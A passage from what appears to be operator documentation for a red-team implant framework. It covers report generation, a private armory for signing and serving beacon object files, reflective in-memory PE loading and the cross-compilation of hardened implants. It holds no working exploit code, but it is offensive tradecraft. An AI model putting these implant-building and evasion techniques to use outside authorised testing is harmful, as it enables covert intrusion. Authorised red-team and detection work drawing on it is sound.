- `kitgen report generate [-e <name>] [-f markdown|json|html] [-o <path>]` — builds a **redacted** report from the engagement's isolated audit log. The **`html`** format is a single self-contained file that additionally folds in: extracted **IOCs** (hosts, peer-ids and implant hashes derived from the audit trail, redacted-by-default with well-known prefixes applied), a **MITRE ATT&CK technique breakdown** (per-run frequency, sourced from the audit entries' TTP tags — see [OpSec and the Honesty Contract](OpSec-and-Honesty-Contract.md#attck-ttp-tagging--the-coverage-tripwire)), the **operator journal** notes, and any **screenshots** base64-embedded inline (no external assets). The same export is reachable from the web console's audit panel when a `-engagement` is active.
- **Operator journal (`note`)** — a per-engagement Markdown notepad (`notes/notebook.jsonl`) that survives a controller restart and feeds the report's notes section. Add entries with the `note` command (REPL) or the web-console notepad; attach screenshots with `note screenshot <file> [caption]`. Distinct from `notes` (per-peer annotation). See [Command Reference](Command-Reference.md).

State root: `$RD_ENGAGEMENTS_DIR` (else `~/.cache/app-build/engagements`). No secrets are accepted as arguments here. Switching the active engagement at runtime also re-points the [BlueCheck](Command-Reference.md) monitor at that engagement's directory (`Monitor.Relocate`), so burn verdicts and config stay per-engagement.

## Private BOF armory (`kitgen armory`)

`init`, `add`, `build` (compile a `.c` BOF with gcc/cross-gcc), `list`, `info`, `serve` (loopback Private Armory Server, default `127.0.0.1:9090`). BOFs can be Ed25519-signed with `--sign <priv-b64>`. Cross-compile matrix: linux/x64→gcc, linux/arm64→aarch64-linux-gnu-gcc, windows/x64→x86_64-w64-mingw32-gcc.

**BOF-PE — full native PE as an armory artifact.** `armory add` also accepts a complete EXE/DLL: `--format` auto-detects `pe` from the `MZ` magic (stored as `<name>_<os>_<arch>.pe`, no `--entry`), and it is then signed / cached / mesh-distributed **exactly like a COFF BOF**. The rascal detonates it in-memory via the **reflective PE loader** (`bof.RunPE`, MITRE T1620) rather than the object loader — this is the same reflective path as `run --reflect` (auto-selects: ELF→memfd on Linux, PE→reflective map on Windows). Paired detection: `detection/sigma/reflective_pe_loader_windows.yml`. Full write-up in **[BOFs → BOF-PE](BOFs.md)**.

## ⚠ Default signing-key leak — rotate before real ops

A prior default keypair was committed to git history **with its matching Ed25519 private key**, permanently burning it. The current source ships **no default key** (`pkg/signing/signing.go` has `publicKeyB64 = ""`) and runs **fail-closed** — a binary built without `RD_OPERATOR_PUBKEY` rejects every command. Because runtime morphing (`morph`) and signed-BOF enforcement (`--require-signed-bofs`) both verify against the baked key, real ops **must rotate**: `kitgen keygen` → bake the new pubkey (`kitgen generate --key <pub>` or `-ldflags -X …publicKeyB64=`) → sign variants with `morph-sign`. **Never re-introduce a private key into the tree.** See [OpSec and Honesty Contract](OpSec-and-Honesty-Contract.md).

*Figure — kitgen: embedded toolchain + source + operator pubkey → hardened cross-compiled rascals.*

```mermaid
graph TD
    subgraph "kitgen Binary (single file)"
        toolchain["Embedded Go Compiler<br/>(go:embed)"]
        source["Embedded Rascal Source<br/>+ Vendored Dependencies"]
    end

    subgraph "Generation"
        toolchain --> extract["Extract to<br/>~/.raccoons-den/toolchain/"]
        source --> tmpdir["Extract to<br/>temp directory"]
        key[Operator Public Key] --> ldflags["-ldflags -X<br/>publicKeyB64=..."]
        extract --> compile
        tmpdir --> compile
        ldflags --> compile[Cross-Compile]
    end

    subgraph "Output"
        compile --> linux_amd64["rascal-linux-amd64"]
        compile --> linux_arm64["rascal-linux-arm64"]
        compile --> darwin_arm64["rascal-darwin-arm64"]
        compile --> windows_amd64["rascal-windows-amd64.exe"]
    end

    compile -.->|"-s -w -trimpath<br/>CGO_ENABLED=0"| hardened[Hardened Static Binary]

    style toolchain fill:#2d6a4f,color:#fff
    style source fill:#2d6a4f,color:#fff
    style hardened fill:#4a1942,color:#fff
```

_Source: `kitgen/`, `pkg/{evasion,buildtag,mutate,morph,signing}/`._
